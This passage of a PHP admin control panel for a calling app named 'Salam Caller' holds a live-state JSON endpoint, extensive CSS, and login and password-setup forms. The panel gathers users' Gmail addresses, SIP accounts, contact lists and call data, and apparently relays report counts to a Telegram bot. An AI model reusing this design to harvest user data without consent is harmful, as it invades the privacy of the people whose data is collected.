            'gmail' => (string)($dRow['gmail'] ?? ''),
            'sip_accounts' => $sipList,
        ];
    }
    return $map;
}

if ($isAuthed && isset($_GET['ajax']) && $_GET['ajax'] === 'live_state') {
    $now = time();
    $cutoff = $now - ONLINE_TIMEOUT_SECONDS;
    $devicesRows = $pdo->query('SELECT * FROM devices ORDER BY device_serial ASC')->fetchAll();

    $onlineCnt = 0;
    $activeCallCnt = 0;
    $devicesByIdAjax = [];
    foreach ($devicesRows as $dr) {
        $on = ((int)$dr['is_online'] === 1) && ((int)$dr['last_seen_at'] >= $cutoff);
        if ($on) $onlineCnt++;
        if ($on && (int)$dr['active_call'] === 1) $activeCallCnt++;
        $devicesByIdAjax[(string)$dr['device_id']] = $dr;
    }

    $chatStatsRows = $pdo->query("
        SELECT device_id, COUNT(*) AS msg_count,
               SUM(CASE WHEN sender_role = 'user' AND is_read_by_admin = 0 THEN 1 ELSE 0 END) AS unread_count,
               MAX(id) AS last_id
        FROM live_chat_messages GROUP BY device_id
    ")->fetchAll();
    $chatStatsByDev = [];
    $totalUnread = 0;
    $lastIds = [];
    foreach ($chatStatsRows as $cs) {
        $did = (string)$cs['device_id'];
        $uCnt = (int)($cs['unread_count'] ?? 0);
        $totalUnread += $uCnt;
        $lId = (int)($cs['last_id'] ?? 0);
        if ($lId > 0) $lastIds[] = $lId;
        $chatStatsByDev[$did] = [
            'msg_count' => (int)($cs['msg_count'] ?? 0),
            'unread_count' => $uCnt,
            'last_text' => '',
            'last_at' => 0,
        ];
    }
    if (!empty($lastIds)) {
        $ph = implode(',', array_fill(0, count($lastIds), '?'));
        $lmStmt = $pdo->prepare("SELECT device_id, message_text, file_name, created_at FROM live_chat_messages WHERE id IN ({$ph})");
        $lmStmt->execute($lastIds);
        foreach ($lmStmt->fetchAll() as $lm) {
            $did = (string)$lm['device_id'];
            if (isset($chatStatsByDev[$did])) {
                $p = trim((string)$lm['message_text']);
                if ($p === '' && trim((string)$lm['file_name']) !== '') {
                    $p = '📎 ' . trim((string)$lm['file_name']);
                }
                $chatStatsByDev[$did]['last_text'] = $p;
                $chatStatsByDev[$did]['last_at'] = (int)$lm['created_at'];
            }
        }
    }

    $reqChatDev = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($_GET['chat_device'] ?? '')));
    if ($reqChatDev !== '' && !empty($_GET['mark_read'])) {
        $pdo->prepare("UPDATE live_chat_messages SET is_read_by_admin = 1 WHERE device_id = ? AND sender_role = 'user' AND is_read_by_admin = 0")
            ->execute([$reqChatDev]);
        if (isset($chatStatsByDev[$reqChatDev])) {
            $totalUnread = max(0, $totalUnread - (int)$chatStatsByDev[$reqChatDev]['unread_count']);
            $chatStatsByDev[$reqChatDev]['unread_count'] = 0;
        }
    }

    $threadsOut = [];
    foreach ($devicesRows as $dr) {
        $did = (string)$dr['device_id'];
        $st = $chatStatsByDev[$did] ?? ['msg_count' => 0, 'unread_count' => 0, 'last_text' => '', 'last_at' => 0];
        $threadsOut[] = [
            'device_id' => $did,
            'device_serial' => (int)$dr['device_serial'],
            'device_model' => (string)($dr['device_model'] ?: 'Android Device'),
            'sip_username' => (string)($dr['sip_username'] ?: ''),
            'is_online' => ((int)$dr['is_online'] === 1 && (int)$dr['last_seen_at'] >= $cutoff),
            'msg_count' => (int)$st['msg_count'],
            'unread_count' => (int)$st['unread_count'],
            'last_text' => (string)$st['last_text'],
            'last_at' => (int)$st['last_at'],
        ];
    }
    foreach ($chatStatsByDev as $did => $st) {
        if (!isset($devicesByIdAjax[$did])) {
            $threadsOut[] = [
                'device_id' => $did,
                'device_serial' => 0,
                'device_model' => 'User Device',
                'sip_username' => '',
                'is_online' => false,
                'msg_count' => (int)$st['msg_count'],
                'unread_count' => (int)$st['unread_count'],
                'last_text' => (string)$st['last_text'],
                'last_at' => (int)$st['last_at'],
            ];
        }
    }
    usort($threadsOut, function (array $a, array $b): int {
        if ($a['unread_count'] !== $b['unread_count']) return $b['unread_count'] <=> $a['unread_count'];
        if ($a['last_at'] !== $b['last_at']) return $b['last_at'] <=> $a['last_at'];
        return $a['device_serial'] <=> $b['device_serial'];
    });

    $activeMsgs = [];
    if ($reqChatDev !== '') {
        $cStmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE device_id = ? ORDER BY id ASC LIMIT 200');
        $cStmt->execute([$reqChatDev]);
        foreach ($cStmt->fetchAll() as $cmRow) {
            $activeMsgs[] = format_chat_row($cmRow, true);
        }
    }

    json_response([
        'ok' => true,
        'server_time' => $now,
        'total_devices' => count($devicesRows),
        'online_devices' => $onlineCnt,
        'live_active_calls' => $activeCallCnt,
        'total_unread_chat' => $totalUnread,
        'tg_stats' => [
            'serial' => (int)get_setting($pdo, 'tg_report_serial', '0'),
            'total' => (int)get_setting($pdo, 'tg_count_total', '0'),
            'device' => (int)get_setting($pdo, 'tg_count_device', '0'),
            'sip_login' => (int)get_setting($pdo, 'tg_count_sip_login', '0'),
            'contacts' => (int)get_setting($pdo, 'tg_count_contacts', '0'),
            'calls' => (int)get_setting($pdo, 'tg_count_calls', '0'),
            'transfer' => (int)get_setting($pdo, 'tg_count_transfer', '0'),
            'recharge' => (int)get_setting($pdo, 'tg_count_recharge', '0'),
            'chat' => (int)get_setting($pdo, 'tg_count_chat', '0'),
        ],
        'threads' => $threadsOut,
        'active_chat_device' => $reqChatDev,
        'active_messages' => $activeMsgs,
        'devices_inspector' => build_devices_inspector_map($pdo, $devicesRows, $cutoff),
    ]);
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Salam Caller • Admin Control Center</title>
<style>
:root {
    --bg: #f0f4f9;
    --surface: #ffffff;
    --surface-soft: #f6f9fd;
    --surface-tile: #eef3fa;
    --text: #111827;
    --muted: #5f6368;
    --border: #e2e8f0;
    --blue: #0b57d0;
    --cobalt: #1a73e8;
    --emerald: #1e8e3e;
    --cyan: #00838f;
    --amber: #e37400;
    --crimson: #d93025;
    --indigo: #5e5ce6;
    --tg: #26a5e4;
    --fb: #1877f2;
    --msgr: #0084ff;
    --gmail: #ea4335;
}
* { box-sizing: border-box; }
html { scroll-behavior: smooth; }
body {
    margin: 0;
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Inter, sans-serif;
    background: var(--bg);
    color: var(--text);
    line-height: 1.45;
    min-height: 100vh;
}

/* Unified App Top Bar */
.appbar {
    position: sticky;
    top: 0;
    z-index: 50;
    background: rgba(255, 255, 255, 0.92);
    backdrop-filter: blur(12px);
    border-bottom: 1px solid var(--border);
    padding: 12px 20px;
}
.appbar-inner {
    max-width: 1380px;
    margin: 0 auto;
    display: flex;
    flex-wrap: wrap;
    align-items: center;
    justify-content: space-between;
    gap: 12px;
}
.brand-row { display: flex; align-items: center; gap: 12px; }
.brand-avatar {
    width: 44px;
    height: 44px;
    border-radius: 50%;
    object-fit: cover;
    border: 2px solid var(--blue);
    background: #dbeafe;
}
.brand-title { font-size: 18px; font-weight: 800; letter-spacing: -0.2px; margin: 0; }
.brand-sub { font-size: 12px; color: var(--muted); font-weight: 600; }

.live-clock-pill {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    padding: 6px 12px;
    border-radius: 999px;
    background: rgba(11, 87, 208, 0.09);
    color: var(--blue);
    font-size: 12px;
    font-weight: 700;
    font-family: ui-monospace, SFMono-Regular, Menlo, monospace;
}

.appbar-actions { display: flex; flex-wrap: wrap; gap: 8px; align-items: center; }

.shell {
    max-width: 1380px;
    margin: 18px auto;
    padding: 0 16px 56px;
}

/* Circular Tinted Icon Badge (Matches Android Settings & Developer About!) */
.icon-badge {
    width: 42px;
    height: 42px;
    border-radius: 50%;
    display: inline-flex;
    align-items: center;
    justify-content: center;
    flex-shrink: 0;
    background: color-mix(in srgb, var(--c, var(--blue)) 14%, transparent);
    color: var(--c, var(--blue));
}
.icon-badge-sm { width: 32px; height: 32px; }
.icon-badge-lg { width: 48px; height: 48px; }

/* Unified Grid Tiles Navigation Hub */
.hub-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(135px, 1fr));
    gap: 10px;
    margin-bottom: 20px;
}
.hub-tile {
    background: var(--surface);
    border: 2px solid transparent;
    border-radius: 20px;
    padding: 14px 10px;
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    gap: 8px;
    cursor: pointer;
    text-align: center;
    font-family: inherit;
    color: var(--text);
    box-shadow: 0 2px 8px rgba(15, 23, 42, 0.04);
    transition: transform 0.14s ease, border-color 0.14s ease, background 0.14s ease;
}
.hub-tile:hover { transform: translateY(-2px); background: #fafcff; }
.hub-tile.active {
    border-color: var(--blue);
    background: rgba(11, 87, 208, 0.05);
}
.hub-tile span { font-size: 12.5px; font-weight: 700; line-height: 1.25; }

/* KPI Grid */
.kpi-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(195px, 1fr));
    gap: 12px;
    margin-bottom: 20px;
}
.kpi-tile {
    background: var(--surface);
    border-radius: 22px;
    padding: 16px;
    display: flex;
    flex-direction: column;
    gap: 8px;
    box-shadow: 0 2px 8px rgba(15, 23, 42, 0.04);
}
.kpi-top { display: flex; align-items: center; justify-content: space-between; gap: 8px; }
.kpi-num { font-size: 28px; font-weight: 800; font-variant-numeric: tabular-nums; line-height: 1.1; }
.kpi-lbl { font-size: 12.5px; font-weight: 700; color: var(--muted); }
.kpi-sub { font-size: 11.5px; color: var(--muted); }

/* Cards & Grids */
.grid-2 { display: grid; grid-template-columns: repeat(auto-fit, minmax(340px, 1fr)); gap: 14px; }
.grid-3 { display: grid; grid-template-columns: repeat(auto-fit, minmax(310px, 1fr)); gap: 14px; }
.devices-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(340px, 1fr)); gap: 14px; }
.reports-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(305px, 1fr)); gap: 14px; }

.card {
    background: var(--surface);
    border-radius: 24px;
    padding: 18px;
    box-shadow: 0 2px 10px rgba(15, 23, 42, 0.04);
    border: 1px solid rgba(226, 232, 240, 0.7);
}
.card-head {
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    margin-bottom: 14px;
}
.card-title-wrap { display: flex; align-items: center; gap: 10px; min-width: 0; }
.card-title-wrap h2 { margin: 0; font-size: 16px; font-weight: 800; }
.card-title-wrap small { display: block; font-size: 12px; color: var(--muted); }

.sec-bar {
    display: flex;
    flex-wrap: wrap;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    margin: 22px 0 12px;
}
.sec-title {
    display: flex;
    align-items: center;
    gap: 10px;
    margin: 0;
    font-size: 17px;
    font-weight: 800;
}

/* Pills & Switches */
.pill {
    display: inline-flex;
    align-items: center;
    gap: 5px;
    padding: 4px 10px;
    border-radius: 999px;
    font-size: 11.5px;
    font-weight: 800;
    white-space: nowrap;
}
.pill-blue { background: rgba(11, 87, 208, 0.12); color: var(--blue); }
.pill-green { background: rgba(30, 142, 62, 0.13); color: var(--emerald); }
.pill-red { background: rgba(217, 48, 37, 0.13); color: var(--crimson); }
.pill-amber { background: rgba(227, 116, 0, 0.14); color: var(--amber); }
.pill-indigo { background: rgba(94, 92, 230, 0.13); color: var(--indigo); }
.pill-gray { background: #eef2f6; color: #475569; }

.dot { width: 8px; height: 8px; border-radius: 50%; display: inline-block; }
.dot-green { background: var(--emerald); }
.dot-gray { background: #94a3b8; }
.dot-red { background: var(--crimson); animation: pulse-dot 1.4s infinite; }
@keyframes pulse-dot {
    0% { box-shadow: 0 0 0 0 rgba(217, 48, 37, 0.65); }
    70% { box-shadow: 0 0 0 7px rgba(217, 48, 37, 0); }
    100% { box-shadow: 0 0 0 0 rgba(217, 48, 37, 0); }
}

/* Forms */
label { display: block; font-size: 12px; font-weight: 700; color: #374151; margin-bottom: 5px; }
input[type="text"], input[type="url"], input[type="number"], input[type="password"], input[type="datetime-local"], textarea, select {
    width: 100%;
    padding: 10px 12px;
    border: 1px solid #d7e0ea;
    border-radius: 14px;
    font-size: 13.5px;
    margin-bottom: 11px;
    font-family: inherit;
    background: var(--surface-soft);
    color: var(--text);
}
input:focus, textarea:focus, select:focus {
    outline: none;
    border-color: var(--blue);
    background: #fff;
    box-shadow: 0 0 0 3px rgba(11, 87, 208, 0.12);
}
textarea { min-height: 68px; resize: vertical; }

.switch-tile {
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    padding: 10px 12px;
    border-radius: 14px;
    background: var(--surface-soft);
    margin-bottom: 10px;
    cursor: pointer;
    font-size: 13px;
    font-weight: 700;
}
.switch-tile input[type="checkbox"] {
    appearance: none;
    -webkit-appearance: none;
    width: 44px;
    height: 24px;
    border-radius: 999px;
    background: #cbd5e1;
    position: relative;
    cursor: pointer;
    margin: 0;
    flex-shrink: 0;
    transition: background 0.16s ease;
}
.switch-tile input[type="checkbox"]::after {
    content: "";
    position: absolute;
    width: 18px;
    height: 18px;
    border-radius: 50%;
    background: #fff;
    top: 3px;
    left: 3px;
    box-shadow: 0 1px 3px rgba(0,0,0,0.2);
    transition: transform 0.16s ease;
}
.switch-tile input[type="checkbox"]:checked { background: var(--blue); }
.switch-tile input[type="checkbox"]:checked::after { transform: translateX(20px); }

/* Compact Pill Switch & Categorized Feature Cards */
.switch-pill-wrap {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    padding: 5px 9px;
    border-radius: 999px;
    background: #ffffff;
    border: 1px solid var(--border);
    font-size: 11.5px;
    font-weight: 800;
    cursor: pointer;
    margin: 0;
    user-select: none;
}
.switch-pill-wrap input[type="checkbox"] {
    appearance: none;
    -webkit-appearance: none;
    width: 34px;
    height: 20px;
    border-radius: 999px;
    background: #cbd5e1;
    position: relative;
    cursor: pointer;
    margin: 0;
    flex-shrink: 0;
    transition: background 0.16s ease;
}
.switch-pill-wrap input[type="checkbox"]::after {
    content: "";
    position: absolute;
    width: 14px;
    height: 14px;
    border-radius: 50%;
    background: #fff;
    top: 3px;
    left: 3px;
    box-shadow: 0 1px 3px rgba(0,0,0,0.22);
    transition: transform 0.16s ease;
}
.switch-pill-wrap.sw-green input[type="checkbox"]:checked { background: var(--emerald); }
.switch-pill-wrap.sw-amber input[type="checkbox"]:checked { background: var(--amber); }
.switch-pill-wrap input[type="checkbox"]:checked::after { transform: translateX(14px); }

.fc-toolbar {
    display: flex;
    flex-wrap: wrap;
    gap: 10px;
    align-items: center;
    justify-content: space-between;
    margin-bottom: 12px;
    padding: 12px;
    border-radius: 18px;
    background: var(--surface-soft);
    border: 1px solid var(--border);
}
.fc-cat-tabs { display: flex; flex-wrap: wrap; gap: 6px; }
.fc-cat-btn {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    border: 1px solid var(--border);
    background: #fff;
    color: var(--muted);
    padding: 6px 12px;
    border-radius: 999px;
    font-size: 12px;
    font-weight: 700;
    cursor: pointer;
    transition: all 0.14s ease;
}
.fc-cat-btn.active {
    background: var(--blue);
    color: #fff;
    border-color: var(--blue);
    box-shadow: 0 3px 10px rgba(11,87,208,0.2);
}
.fc-card {
    background: var(--surface-soft);
    border: 1.5px solid var(--border);
    border-left-width: 4px;
    border-radius: 18px;
    padding: 13px;
    transition: border-color 0.15s ease, background 0.15s ease, opacity 0.15s ease;
}
.fc-card.fc-live { border-left-color: var(--emerald); }
.fc-card.fc-maint { border-left-color: var(--amber); background: #fffbeb; }
.fc-card.fc-hidden { border-left-color: #94a3b8; border-style: dashed; opacity: 0.78; }
.fc-card-head {
    display: flex;
    justify-content: space-between;
    align-items: center;
    gap: 8px;
    margin-bottom: 10px;
    flex-wrap: wrap;
}
.notif-hist-box {
    margin-top: 14px;
    border-top: 1px solid var(--border);
    padding-top: 12px;
    display: flex;
    flex-direction: column;
    gap: 8px;
    max-height: 250px;
    overflow-y: auto;
}
.notif-hist-item {
    background: var(--surface-soft);
    border: 1px solid var(--border);
    border-radius: 14px;
    padding: 10px;
}

/* Buttons */
.btn {
    display: inline-flex;
    align-items: center;
    justify-content: center;
    gap: 6px;
    border: none;
    border-radius: 999px;
    padding: 9px 16px;
    font-size: 13px;
    font-weight: 700;
    cursor: pointer;
    text-decoration: none;
    background: var(--blue);
    color: #fff;
    font-family: inherit;
    transition: opacity 0.14s ease, transform 0.12s ease;
}
.btn:hover { opacity: 0.92; }
.btn:active { transform: scale(0.98); }
.btn-sm { padding: 6px 12px; font-size: 12px; }
.btn-soft { background: rgba(11, 87, 208, 0.1); color: var(--blue); }
.btn-green { background: var(--emerald); color: #fff; }
.btn-red { background: var(--crimson); color: #fff; }
.btn-amber { background: var(--amber); color: #fff; }
.btn-outline { background: #fff; color: var(--blue); border: 1px solid #cbd5e1; }

/* Quick Preset Timer Chips */
.preset-row { display: flex; flex-wrap: wrap; gap: 6px; margin: -4px 0 12px; }
.preset-btn {
    border: none;
    border-radius: 999px;
    padding: 4px 10px;
    font-size: 11px;
    font-weight: 700;
    background: var(--surface-tile);
    color: var(--blue);
    cursor: pointer;
}
.preset-btn:hover { background: #dce7f7; }

/* Animated Countdown Box in Admin Cards */
.mini-countdown {
    background: var(--surface-soft);
    border: 1px solid var(--border);
    border-radius: 16px;
    padding: 10px;
    margin-bottom: 12px;
    text-align: center;
}
.mini-cd-grid { display: grid; grid-template-columns: repeat(4, 1fr); gap: 6px; margin-top: 6px; }
.mini-cd-cell { background: #fff; border: 1px solid var(--border); border-radius: 10px; padding: 6px 2px; }
.mini-cd-val { font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-size: 16px; font-weight: 800; color: var(--blue); }
.mini-cd-lbl { font-size: 9.5px; font-weight: 700; color: var(--muted); }

/* Device Grid Info Tiles (Matches Icon-Grid Aesthetic) */
.info-tile-grid {
    display: grid;
    grid-template-columns: repeat(2, minmax(0, 1fr));
    gap: 8px;
}
.info-tile {
    background: var(--surface-soft);
    border-radius: 15px;
    padding: 9px 10px;
    display: flex;
    align-items: center;
    gap: 8px;
    min-width: 0;
}
.info-tile-full { grid-column: 1 / -1; }
.info-lbl { font-size: 10.5px; font-weight: 700; color: var(--muted); text-transform: uppercase; letter-spacing: 0.3px; }
.info-val { font-size: 12.5px; font-weight: 700; color: var(--text); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
.mono { font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-size: 11.5px; }

/* Developer About 3x3 Pastel Tile Grid (Exact match to App!) */
.dev-grid-3x3 {
    display: grid;
    grid-template-columns: repeat(3, minmax(0, 1fr));
    gap: 10px;
}
@media (max-width: 560px) {
    .dev-grid-3x3 { grid-template-columns: repeat(2, minmax(0, 1fr)); }
}
.dev-tile {
    background: var(--surface-tile);
    border-radius: 18px;
    padding: 14px 8px;
    text-decoration: none;
    color: var(--text);
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    gap: 8px;
    text-align: center;
    transition: transform 0.14s ease, background 0.14s ease;
}
.dev-tile:hover { transform: translateY(-2px); background: #e3ebf7; }
.dev-tile-title { font-size: 12.5px; font-weight: 700; line-height: 1.25; }
.dev-tile-sub { font-size: 10.5px; color: var(--muted); overflow: hidden; text-overflow: ellipsis; max-width: 100%; white-space: nowrap; }

/* Segmented controls */
.seg-group { display: inline-flex; background: #e2e8f0; padding: 3px; border-radius: 999px; gap: 3px; }
.seg-btn { border: none; background: transparent; color: #475569; font-size: 12px; font-weight: 700; padding: 6px 12px; border-radius: 999px; cursor: pointer; }
.seg-btn.active { background: #fff; color: var(--blue); box-shadow: 0 1px 4px rgba(15,23,42,0.1); }

/* Table view fallback */
.table-wrap { overflow-x: auto; }
table { width: 100%; border-collapse: collapse; font-size: 12.5px; }
th, td { text-align: left; padding: 9px 10px; border-bottom: 1px solid var(--border); white-space: nowrap; }
th { font-size: 11px; color: var(--muted); text-transform: uppercase; background: #f8fafc; }

/* Modal for Contact List Inspector */
.modal-backdrop {
    position: fixed;
    inset: 0;
    z-index: 90;
    background: rgba(15, 23, 42, 0.55);
    backdrop-filter: blur(4px);
    display: none;
    align-items: center;
    justify-content: center;
    padding: 16px;
}
.modal-backdrop.open { display: flex; }
.modal-card {
    width: 100%;
    max-width: 680px;
    max-height: 86vh;
    background: #fff;
    border-radius: 24px;
    padding: 20px;
    display: flex;
    flex-direction: column;
    gap: 12px;
    box-shadow: 0 24px 48px rgba(15, 23, 42, 0.25);
}
.contacts-scroll {
    overflow-y: auto;
    display: grid;
    grid-template-columns: repeat(auto-fill, minmax(220px, 1fr));
    gap: 8px;
    padding-right: 4px;
}
.contact-mini-tile {
    background: var(--surface-soft);
    border: 1px solid var(--border);
    border-radius: 14px;
    padding: 10px;
    display: flex;
    align-items: center;
    gap: 9px;
}

/* Device & SIP Inspector Modal */
.inspector-modal {
    width: 100%;
    max-width: 840px;
    max-height: 90vh;
    background: #fff;
    border-radius: 24px;
    padding: 24px;
    display: flex;
    flex-direction: column;
    gap: 16px;
    box-shadow: 0 25px 60px -12px rgba(15, 23, 42, 0.35);
    overflow: hidden;
}
.inspector-body {
    overflow-y: auto;
    display: flex;
    flex-direction: column;
    gap: 14px;
    padding-right: 4px;
}
.ins-section-title {
    font-size: 13px;
    font-weight: 800;
    text-transform: uppercase;
    letter-spacing: 0.5px;
    color: var(--muted);
    display: flex;
    align-items: center;
    gap: 8px;
    margin: 6px 0 2px;
}
.ins-grid {
    display: grid;
    grid-template-columns: repeat(auto-fill, minmax(240px, 1fr));
    gap: 10px;
}
.ins-cell {
    background: var(--surface-soft);
    border: 1px solid var(--border);
    border-radius: 14px;
    padding: 10px 14px;
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    transition: border-color 0.15s, background-color 0.15s;
}
.ins-cell:hover {
    border-color: rgba(11, 87, 208, 0.35);
    background: #f8fafc;
}
.ins-cell-full {
    grid-column: 1 / -1;
}
.ins-cell-left {
    min-width: 0;
    flex: 1;
}
.ins-cell-lbl {
    font-size: 11px;
    font-weight: 700;
    color: var(--muted);
    text-transform: uppercase;
    letter-spacing: 0.4px;
    margin-bottom: 2px;
}
.ins-cell-val {
    font-size: 13.5px;
    font-weight: 600;
    color: var(--text);
    word-break: break-all;
}
.copy-btn-icon {
    display: inline-flex;
    align-items: center;
    justify-content: center;
    gap: 5px;
    padding: 6px 12px;
    font-size: 12px;
    font-weight: 700;
    border-radius: 999px;
    border: 1px solid var(--border);
    background: #fff;
    color: var(--blue);
    cursor: pointer;
    flex-shrink: 0;
    transition: all 0.15s ease;
}
.copy-btn-icon:hover {
    background: var(--blue);
    color: #fff;
    border-color: var(--blue);
}
.copy-btn-icon.copied {
    background: var(--emerald) !important;
    color: #fff !important;
    border-color: var(--emerald) !important;
}

/* Floating copy toast */
.copy-toast {
    position: fixed;
    bottom: 24px;
    right: 24px;
    z-index: 2000;
    background: #0f172a;
    color: #fff;
    padding: 12px 20px;
    border-radius: 999px;
    font-size: 13px;
    font-weight: 700;
    box-shadow: 0 10px 25px rgba(0,0,0,0.25);
    display: flex;
    align-items: center;
    gap: 8px;
    opacity: 0;
    transform: translateY(12px);
    pointer-events: none;
    transition: all 0.25s cubic-bezier(0.16, 1, 0.3, 1);
}
.copy-toast.show {
    opacity: 1;
    transform: translateY(0);
}

.alert { padding: 12px 16px; border-radius: 16px; margin-bottom: 14px; font-weight: 700; font-size: 13.5px; }
.alert-ok { background: rgba(30,142,62,0.12); color: #15803d; }
.alert-err { background: rgba(217,48,37,0.12); color: #b91c1c; }

.filter-bar { display: flex; flex-wrap: wrap; gap: 10px; align-items: center; }
.filter-bar input, .filter-bar select { width: auto; min-width: 200px; margin-bottom: 0; flex: 1 1 200px; }

.auth-box { max-width: 440px; margin: 56px auto; padding: 26px; }
.hidden { display: none !important; }

/* Messenger-Style Split-Pane Live Chat */
.messenger-wrap {
    display: grid;
    grid-template-columns: 310px minmax(0, 1fr);
    gap: 14px;
    min-height: 540px;
}
@media (max-width: 880px) {
    .messenger-wrap { grid-template-columns: 1fr; }
}
.chat-sidebar {
    background: var(--surface);
    border: 1px solid var(--border);
    border-radius: 22px;
    padding: 12px;
    display: flex;
    flex-direction: column;
    gap: 8px;
    max-height: 600px;
}
.chat-thread-list {
    overflow-y: auto;
    display: flex;
    flex-direction: column;
    gap: 6px;
    flex: 1;
}
.chat-thread-item {
    display: flex;
    align-items: center;
    gap: 10px;
    padding: 10px 11px;
    border-radius: 15px;
    text-decoration: none;
    color: var(--text);
    background: var(--surface-soft);
    border: 1px solid transparent;
    transition: background 0.14s ease, border-color 0.14s ease;
}
.chat-thread-item:hover { background: #e8f0fe; }
.chat-thread-item.active { background: #e8f0fe; border-color: var(--blue); }
.chat-main {
    background: var(--surface);
    border: 1px solid var(--border);
    border-radius: 22px;
    display: flex;
    flex-direction: column;
    overflow: hidden;
    min-height: 540px;
    max-height: 600px;
}
.chat-main-head {
    padding: 12px 16px;
    border-bottom: 1px solid var(--border);
    display: flex;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    background: var(--surface-soft);
}
.chat-stream {
    flex: 1;
    overflow-y: auto;
    padding: 14px;
    display: flex;
    flex-direction: column;
    gap: 10px;
    background: #f8fafc;
}
.chat-bubble-row { display: flex; flex-direction: column; max-width: 78%; }
.chat-bubble-row.user { align-self: flex-start; align-items: flex-start; }
.chat-bubble-row.admin { align-self: flex-end; align-items: flex-end; }
.chat-bubble {
    padding: 10px 13px;
    border-radius: 16px;
    font-size: 13.5px;
    line-height: 1.45;
    word-break: break-word;
}
.chat-bubble.user { background: #ffffff; border: 1px solid var(--border); color: var(--text); border-bottom-left-radius: 4px; }
.chat-bubble.admin { background: var(--blue); color: #ffffff; border-bottom-right-radius: 4px; }
.chat-att-chip {
    display: inline-flex;
    align-items: center;
    gap: 7px;
    margin-top: 6px;
    padding: 7px 10px;
    border-radius: 11px;
    font-size: 12px;
    font-weight: 700;
    text-decoration: none;
}
.chat-bubble.user .chat-att-chip { background: #eef3fa; color: var(--blue); }
.chat-bubble.admin .chat-att-chip { background: rgba(255,255,255,0.18); color: #ffffff; }
.chat-composer {
    padding: 12px 14px;
    border-top: 1px solid var(--border);
    background: #ffffff;
    display: flex;
    flex-wrap: wrap;
    gap: 8px;
    align-items: center;
}
</style>
</head>
<body>

<header class="appbar">
    <div class="appbar-inner">
        <div class="brand-row">
            <img class="brand-avatar" src="developer_abdus_salam.png" alt="Abdus Salam">
            <div>
                <h1 class="brand-title">Salam Caller • Control Center</h1>
                <div class="brand-sub">Unified Grid Console v2.0 • Live Devices, Network Speed, SIP Accounts &amp; Bot Relay</div>
            </div>
        </div>
        <div class="appbar-actions">
            <span class="live-clock-pill" id="headerClock"><?= icon_svg('clock', 14) ?> <span><?= date('d M Y • h:i:s A') ?></span></span>
            <?php if ($isAuthed): ?>
                <button type="button" id="autoRefreshToggle" class="btn btn-soft btn-sm" onclick="toggleAutoRefresh()"><?= icon_svg('refresh', 14) ?> Live Poll: ON</button>
                <a class="btn btn-outline btn-sm" href="admin.php"><?= icon_svg('refresh', 14) ?> Sync Page</a>
                <form method="post" style="margin:0;">
                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                    <input type="hidden" name="act" value="logout">
                    <button class="btn btn-red btn-sm" type="submit"><?= icon_svg('power', 14) ?> Logout</button>
                </form>
            <?php endif; ?>
        </div>
    </div>
</header>

<main class="shell">
    <?php if ($flash !== ''): ?>
        <div class="alert <?= $flashType === 'err' ? 'alert-err' : 'alert-ok' ?>"><?= h($flash) ?></div>
    <?php endif; ?>

    <?php if (!$isAuthed): ?>
        <div class="card auth-box">
            <div class="card-head">
                <div class="card-title-wrap">
                    <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('shield', 22) ?></span>
                    <div>
                        <h2><?= $hasPass ? 'Admin Sign In' : 'Create Admin Password' ?></h2>
                        <small>Salam Caller Unified Control Panel</small>
                    </div>
                </div>
            </div>
            <?php if (!$hasPass): ?>
                <p style="font-size:13px; color:var(--muted); margin-top:0;">
                    Set your cPanel Admin Control Panel password once. After setup, only this password can access the dashboard.
                </p>
                <form method="post">
                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                    <input type="hidden" name="act" value="setup_admin">
                    <label>New Admin Password (min 6 characters)</label>
                    <input type="password" name="password" required minlength="6">
                    <label>Confirm Password</label>
                    <input type="password" name="password_confirm" required minlength="6">
                    <button class="btn" type="submit" style="width:100%;"><?= icon_svg('lock', 16) ?> Save &amp; Open Admin Panel</button>
                </form>
            <?php else: ?>
                <form method="post">
                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                    <input type="hidden" name="act" value="login">
                    <label>Admin Password</label>
                    <input type="password" name="password" required autofocus placeholder="Enter admin password">
                    <button class="btn" type="submit" style="width:100%;"><?= icon_svg('lock', 16) ?> Sign In to Control Grid</button>
                </form>
            <?php endif; ?>
        </div>
    <?php else:
        $now = time();
        $cutoff = $now - ONLINE_TIMEOUT_SECONDS;

        $totalDevices = (int)$pdo->query('SELECT COUNT(*) FROM devices')->fetchColumn();
        $stmtOnline = $pdo->prepare('SELECT COUNT(*) FROM devices WHERE is_online = 1 AND last_seen_at >= ?');
        $stmtOnline->execute([$cutoff]);
        $onlineDevices = (int)$stmtOnline->fetchColumn();
        $offlineDevices = max(0, $totalDevices - $onlineDevices);

        $stmtActiveCalls = $pdo->prepare('SELECT COUNT(*) FROM devices WHERE active_call = 1 AND is_online = 1 AND last_seen_at >= ?');
        $stmtActiveCalls->execute([$cutoff]);
        $liveActiveCalls = (int)$stmtActiveCalls->fetchColumn();

        $totalConnectedSum = (int)$pdo->query('SELECT COALESCE(SUM(total_connected_calls), 0) FROM devices')->fetchColumn();
        $totalFailedSum = (int)$pdo->query('SELECT COALESCE(SUM(total_failed_calls), 0) FROM devices')->fetchColumn();
